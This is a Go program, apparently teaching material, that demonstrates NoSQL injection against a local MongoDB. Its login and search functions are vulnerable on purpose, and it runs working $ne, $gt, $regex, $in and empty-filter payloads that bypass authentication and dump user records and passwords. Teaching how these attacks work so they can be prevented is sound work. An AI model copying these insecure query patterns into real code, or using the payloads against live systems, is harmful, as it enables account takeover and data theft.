// NoSQL Injection — MongoDB — FOR EDUCATIONAL PURPOSES
//
// ⚠️  WARNING: This code demonstrates VULNERABLE patterns.
// ⚠️  NEVER accept unvalidated user input for MongoDB queries.
// ⚠️  This is for LEARNING how attacks work so you can PREVENT them.
//
// NoSQL injection in MongoDB occurs when user input is used directly
// in query filters without type validation. Attackers can send JSON
// objects instead of strings to manipulate query operators.

package main

import (
	"context"
	"fmt"
	"log"
	"strings"
	"time"

	"go.mongodb.org/mongo-driver/bson"
	"go.mongodb.org/mongo-driver/mongo"
	"go.mongodb.org/mongo-driver/mongo/options"
)

// User represents a MongoDB user document
type User struct {
	ID       string `bson:"_id,omitempty" json:"id"`
	Username string `bson:"username" json:"username"`
	Password string `bson:"password" json:"password"`
	Email    string `bson:"email" json:"email"`
	Role     string `bson:"role" json:"role"`
}

// ============================================================
// VULNERABLE FUNCTIONS — NEVER USE IN PRODUCTION
// ============================================================

// vulnerableLogin accepts interface{} for credentials.
// When JSON is deserialized into interface{}, MongoDB operators
// like {"$ne": ""} are preserved as bson.M objects, not strings.
//
// VULNERABLE PAYLOAD:
//   Input JSON: {"username": {"$ne": ""}, "password": {"$ne": ""}}
//   This matches ALL documents where username != "" AND password != ""
//   → Returns the FIRST user → Authentication BYPASSED!
func vulnerableLogin(collection *mongo.Collection, ctx context.Context, username, password interface{}) (*User, error) {
	// ⚠️ DANGEROUS: No type validation — attacker controls the filter!
	filter := bson.M{
		"username": username,
		"password": password,
	}

	fmt.Printf("  [VULNERABLE FILTER]: %v\n", filter)

	var result User
	err := collection.FindOne(ctx, filter).Decode(&result)
	if err != nil {
		if err == mongo.ErrNoDocuments {
			return nil, nil
		}
		return nil, fmt.Errorf("query error: %w", err)
	}
	return &result, nil
}

// vulnerableSearchUser searches without validating input types.
//
// VULNERABLE PAYLOAD:
//   Input JSON: {"username": {"$gt": ""}}
//   Matches ANY document where username > "" (any non-empty string)
//   → Returns the FIRST user in the collection
func vulnerableSearchUser(collection *mongo.Collection, ctx context.Context, username interface{}) (*User, error) {
	// ⚠️ DANGEROUS: No type validation!
	filter := bson.M{"username": username}

	fmt.Printf("  [VULNERABLE FILTER]: %v\n", filter)

	var result User
	err := collection.FindOne(ctx, filter).Decode(&result)
	if err != nil {
		if err == mongo.ErrNoDocuments {
			return nil, nil
		}
		return nil, fmt.Errorf("query error: %w", err)
	}
	return &result, nil
}

// vulnerableFindUsers finds users using unvalidated input.
//
// VULNERABLE PAYLOAD:
//   Input JSON: {"role": {"$in": ["admin", "moderator"]}}
//   Matches all admins AND moderators — attacker controls the filter!
func vulnerableFindUsers(collection *mongo.Collection, ctx context.Context, filter interface{}) ([]User, error) {
	// ⚠️ DANGEROUS: Using raw interface{} as filter!
	cursor, err := collection.Find(ctx, filter)
	if err != nil {
		return nil, fmt.Errorf("query error: %w", err)
	}
	defer cursor.Close(ctx)

	var users []User
	if err := cursor.All(ctx, &users); err != nil {
		return nil, fmt.Errorf("decode error: %w", err)
	}
	return users, nil
}

// ============================================================
// ATTACK DEMONSTRATIONS
// ============================================================

func demonstrateAttacks(collection *mongo.Collection, ctx context.Context) {
	fmt.Println(strings.Repeat("=", 70))
	fmt.Println("  NoSQL INJECTION ATTACK DEMONSTRATIONS")
	fmt.Println(strings.Repeat("=", 70))

	// ─── ATTACK 1: Authentication Bypass with $ne ──────────────
	fmt.Println("\n--- ATTACK 1: Authentication Bypass ($ne operator) ---")
	fmt.Println("  Attacker sends JSON: {\"username\": {\"$ne\": \"\"}, \"password\": {\"$ne\": \"\"}}")
	fmt.Println("  This means: 'where username is not empty AND password is not empty'")
	fmt.Println("  → Matches ALL users with credentials → returns FIRST user")

	// Simulate attacker sending {"$ne": ""} instead of a string
	attackerUsername := bson.M{"$ne": ""} // not a string!
	attackerPassword := bson.M{"$ne": ""} // not a string!

	user, err := vulnerableLogin(collection, ctx, attackerUsername, attackerPassword)
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if user != nil {
		fmt.Printf("  RESULT: Logged in as '%s' (role: %s) — BYPASSED!\n", user.Username, user.Role)
	} else {
		fmt.Println("  RESULT: No match (collection may be empty)")
	}

	// ─── ATTACK 2: Authentication Bypass with $gt ──────────────
	fmt.Println("\n--- ATTACK 2: Authentication Bypass ($gt operator) ---")
	fmt.Println("  Attacker sends JSON: {\"username\": \"admin\", \"password\": {\"$gt\": \"\"}}")
	fmt.Println("  This means: 'where username=admin AND password > \"\" (any non-empty string)'")
	fmt.Println("  → Returns the admin user without knowing the password")

	attackerUsername2 := "admin"
	attackerPassword2 := bson.M{"$gt": ""} // matches any non-empty string

	user, err = vulnerableLogin(collection, ctx, attackerUsername2, attackerPassword2)
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else if user != nil {
		fmt.Printf("  RESULT: Logged in as '%s' — password check BYPASSED!\n", user.Username)
	} else {
		fmt.Println("  RESULT: No match (admin not found)")
	}

	// ─── ATTACK 3: Data Extraction with $regex ─────────────────
	fmt.Println("\n--- ATTACK 3: Data Extraction with $regex ---")
	fmt.Println("  Attacker sends JSON: {\"username\": {\"$regex\": \".*\"}}")
	fmt.Println("  This matches ALL documents → dumps entire collection")

	attackerRegex := bson.M{"$regex": ".*"} // matches everything

	users, err := vulnerableFindUsers(collection, ctx, bson.M{"username": attackerRegex})
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else {
		fmt.Printf("  RESULT: Extracted %d users!\n", len(users))
		for _, u := range users {
			fmt.Printf("    → %s: %s (role: %s)\n", u.Username, u.Email, u.Role)
		}
	}

	// ─── ATTACK 4: Role Escalation with $in ────────────────────
	fmt.Println("\n--- ATTACK 4: Data Extraction with $in ---")
	fmt.Println("  Attacker sends JSON: {\"role\": {\"$in\": [\"admin\", \"moderator\"]}}")
	fmt.Println("  Returns all admins and moderators — attacker controls the filter!")

	attackerIn := bson.M{"$in": []string{"admin", "moderator"}}

	users, err = vulnerableFindUsers(collection, ctx, bson.M{"role": attackerIn})
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else {
		fmt.Printf("  RESULT: Extracted %d privileged users!\n", len(users))
		for _, u := range users {
			fmt.Printf("    → %s (role: %s)\n", u.Username, u.Role)
		}
	}

	// ─── ATTACK 5: Extract All Documents ────────────────────────
	fmt.Println("\n--- ATTACK 5: Extract ALL Documents ---")
	fmt.Println("  Attacker sends JSON: {} (empty filter)")
	fmt.Println("  Empty filter matches ALL documents in the collection")

	users, err = vulnerableFindUsers(collection, ctx, bson.M{})
	if err != nil {
		fmt.Printf("  Error: %v\n", err)
	} else {
		fmt.Printf("  RESULT: Extracted ALL %d users!\n", len(users))
		for _, u := range users {
			fmt.Printf("    → %s: %s (password: %s)\n", u.Username, u.Email, u.Password)
		}
	}
}

// ============================================================
// SETUP
// ============================================================

func setupDatabase(collection *mongo.Collection, ctx context.Context) error {
	// Clear existing data
	_ = collection.Drop(ctx)

	// Insert test users
	users := []interface{}{
		User{Username: "admin", Password: "SuperSecret123!", Email: "admin@company.com", Role: "admin"},
		User{Username: "alice", Password: "password123", Email: "alice@example.com", Role: "user"},
		User{Username: "bob", Password: "bobsecure", Email: "bob@example.com", Role: "user"},
		User{Username: "charlie", Password: "letmein", Email: "charlie@test.com", Role: "moderator"},
	}

	_, err := collection.InsertMany(ctx, users)
	if err != nil {
		return fmt.Errorf("insert error: %w", err)
	}

	fmt.Println("✓ Test database ready with 4 users")
	return nil
}

// ============================================================
// MAIN
// ============================================================

func main() {
	fmt.Println(strings.Repeat("⚠️ ", 20))
	fmt.Println("  NoSQL INJECTION — MongoDB — FOR EDUCATIONAL PURPOSES")
	fmt.Println(strings.Repeat("⚠️ ", 20))
	fmt.Println()
	fmt.Println("This program demonstrates VULNERABLE MongoDB code patterns.")
	fmt.Println("NEVER accept unvalidated user input for NoSQL queries!")
	fmt.Println()

	// Connect to MongoDB
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()

	client, err := mongo.Connect(ctx, options.Client().ApplyURI("mongodb://localhost:27017"))
	if err != nil {
		log.Fatalf("Failed to connect to MongoDB: %v\n"+
			"Make sure MongoDB is running on localhost:27017", err)
	}
	defer client.Disconnect(ctx)

	if err := client.Ping(ctx, nil); err != nil {
		log.Fatalf("Failed to ping MongoDB: %v\n"+
			"Make sure MongoDB is running on localhost:27017", err)
	}

	fmt.Println("✓ Connected to MongoDB\n")

	collection := client.Database("security_demo").Collection("users")

	if err := setupDatabase(collection, ctx); err != nil {
		log.Fatalf("Setup error: %v", err)
	}
	fmt.Println()

	// Run attack demonstrations
	demonstrateAttacks(collection, ctx)

	// Summary
	fmt.Println("\n" + strings.Repeat("=", 70))
	fmt.Println("  SUMMARY: Why NoSQL Injection Is Dangerous")
	fmt.Println(strings.Repeat("=", 70))
	fmt.Println(`
  MongoDB queries accept BSON objects, not just strings. When user input
  is deserialized as interface{}, attackers can send JSON objects with
  MongoDB operators like $ne, $gt, $regex, $in to manipulate queries.

  Common attack vectors:
  • Authentication bypass: {"$ne": ""} matches any non-empty value
  • Data extraction: {"$regex": ".*"} matches all documents
  • Role escalation: {"$in": ["admin"]} returns privileged users
  • Full collection dump: {} empty filter returns everything

  THE FIX: Validate input types, use structs, see 04-nosql-injection-fix/`)
}
